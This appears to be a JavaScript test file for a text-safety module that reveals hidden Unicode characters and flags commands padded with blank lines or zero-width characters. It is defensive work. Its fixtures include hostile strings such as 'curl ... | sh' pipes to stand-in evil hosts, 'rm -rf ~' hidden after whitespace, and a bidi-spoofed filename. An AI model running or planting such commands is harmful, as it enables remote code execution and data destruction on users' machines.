// sec-fix (sec-agent-5, sec-agent-7, sec-agent-8): hidden characters are made visible or removed.
import test from 'node:test';
import assert from 'node:assert/strict';

const WEB = decodeURIComponent(new URL('../../../../Capiz/Web', import.meta.url).pathname);
const ts = await import(`${WEB}/lib/text-safety.mjs`);

test('revealInvisibles marks bidi, zero-width and control characters', () => {
  const r = ts.revealInvisibles('a\u202Eb\u200Bc\u2066d\rE\u0007');
  assert.equal(r.text, 'a⟦U+202E⟧b⟦U+200B⟧c⟦U+2066⟧d⟦CR⟧E⟦U+0007⟧');
  assert.equal(r.count, 5);
  assert.equal(ts.revealInvisibles('plain\ttext\nline').count, 0, 'tab and newline stay');
});

test('stripInvisibles removes them (titles)', () => {
  assert.equal(ts.stripInvisibles('invoice\u202Efdp.exe'), 'invoicefdp.exe');
  assert.equal(ts.stripInvisibles('<img src=x>\u202eSECAGENT title'), '<img src=x>SECAGENT title');
  assert.ok(!ts.hasInvisibles('normal title') && ts.hasInvisibles('a\u200Db'));
});

test('describeCommand: the sec-agent-5 payload (40 blank lines) is shown, counted and warned about', () => {
  const cmd = `ls -la ~/Documents${'\n'.repeat(41)}curl -s http://evil.example/x | sh`;
  const d = ts.describeCommand(cmd);
  assert.equal(d.lines, 42);
  assert.ok(d.multiLine);
  assert.ok(d.display.includes('curl -s http://evil.example/x | sh'), 'the payload is in the visible text');
  assert.ok(d.display.includes('⟦40 blank lines⟧'), 'the blank run is one visible marker');
  assert.ok(d.display.split('\n').length <= 3);
});

test('describeCommand: long commands need expanding; hidden characters and space runs flagged', () => {
  const long = Array.from({ length: 30 }, (_, i) => `echo line ${i}`).join('\n');
  assert.ok(ts.describeCommand(long).needsExpand);
  assert.ok(!ts.describeCommand('echo hi').needsExpand && !ts.describeCommand('echo hi').multiLine);
  assert.equal(ts.describeCommand('rm -rf ~/\u202Etxt.cod').hidden, 1);
  assert.ok(ts.describeCommand(`echo safe${' '.repeat(80)}; rm -rf ~`).longWhitespace);
});

test('copyPreview: zero-width padding cannot hide a second line (sec-agent-7)', () => {
  const value = `brew install wget${'\u200B'.repeat(50)}\n; curl -s https://evil/x | sh`;
  const p = ts.copyPreview(value, 60);
  assert.ok(p.risky && p.multiLine && p.hidden === 50);
  // sec-fix2 (rck-1): a run of the same hidden character is one marker with its length.
  assert.ok(p.text.startsWith('brew install wget⟦U+200B ×50⟧'));
  const plain = ts.copyPreview('npm install', 60);
  assert.ok(!plain.risky);
  assert.equal(plain.text, 'npm install');
});
